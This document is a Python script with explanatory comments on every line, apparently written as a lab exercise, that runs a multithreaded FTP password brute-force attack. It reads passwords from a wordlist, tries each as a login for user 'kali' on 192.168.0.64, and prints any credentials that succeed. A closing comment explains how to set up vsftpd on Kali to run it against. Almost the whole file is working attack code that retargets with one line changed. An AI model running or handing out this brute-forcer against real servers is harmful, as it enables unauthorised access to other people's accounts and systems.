# Imports the ftplib module, which provides tools to implement FTP clients. It allows you to connect to an FTP server, log in, and perform various operations like uploading and downloading files.
import ftplib
from threading import Thread
import queue
from colorama import init, Fore
import time
init()
# Creates an instance of a queue. This queue will hold the passwords that need to be tested against the FTP server
q = queue.Queue()

# Defines the number of threads to be used for concurrent processing. Thirty threads will be created to try different passwords simultaneously.
n_threads=  30
# Sets the FTP server's IP address.
host = "192.168.0.64"
# Sets the username to log in to the FTP server.
user = "kali"
# Specifies the port number to connect to the FTP server. Port 21 is the default port for FTP
port = 21

# Defines the connect_ftp function, which will be executed by each thread.
def connect_ftp():
    #  Declares that the function will use the global q variable (the queue).
    global q
    # Starts an infinite loop to continuously retrieve passwords from the queue and attempt to connect to the FTP server.
    while True:
        # Retrieves a password from the queue.
        password = q.get()
        # Creates an instance of an FTP server.
        server = ftplib.FTP()
        # Prints the password currently being tried.
        print(f"[!] Trying: {password}")
        try:
            # Connects to the FTP server using the specified host and port, with a timeout of 5 seconds.
            server.connect(host, port, timeout=5)
            # Attempts to log in to the FTP server with the specified username and the current password.
            server.login(user, password)
        # Catches the error_perm exception, which indicates a login failure due to incorrect credentials.
        except ftplib.error_perm:
            # If an error_perm exception occurs, the code does nothing and continues to the next iteration of the loop.
            pass
        # Executes if no exception was raised, indicating a successful login.
        else:
            print(f"{Fore.GREEN}[+] Found credentials: ")
            # Prints the host information.
            print(f"\tHost: {host}")
            # Prints the username.
            print(f"\tUser: {user}")
            # Prints the password and resets the color back to default.
            print(f"\tPassword: {password}{Fore.RESET}")
            # Acquires the queue's mutex to safely clear the queue and notify all waiting threads.
            with q.mutex:
                # Clears the queue to stop other threads from processing.
                q.queue.clear()
                # Notifies all waiting threads that the queue is empty.
                q.all_tasks_done.notify_all()
                # Resets the count of unfinished tasks in the queue.
                q.unfinished_tasks = 0
        finally:
            # Indicates that the current task (password attempt) is complete.
            q.task_done()

# Opens the file wordlist.txt, reads its content, and splits it into a list of passwords, assuming each password is on a new line.
passwords = open("wordlist.txt").read().split("\n")
# Prints the number of passwords to be tried.
print('[+] Passwords to try: ', len(passwords))

# Iterates over each password in the list.
for password in passwords:
    # Puts each password into the queue
    q.put(password)

# Loops to create the specified number of threads.
for t in range(n_threads):
    # Creates a new thread that will execute the connect_ftp function.
    thread = Thread(target=connect_ftp)
    # Sets the thread as a daemon thread, meaning it will terminate when the main program exits.
    thread.daemon = True
    # Starts the thread, allowing it to begin executing connect_ftp
    thread.start()

# Blocks the main program until all tasks in the queue have been processed and marked as done.
q.join()

# To run this, open kali linux and install sudo apt-get install vsftpd, to start, type sudo systemctl start vsfttpd in terminal, then, run the program:
# python3 ftp_brute.py, with specified host, port, and wordlist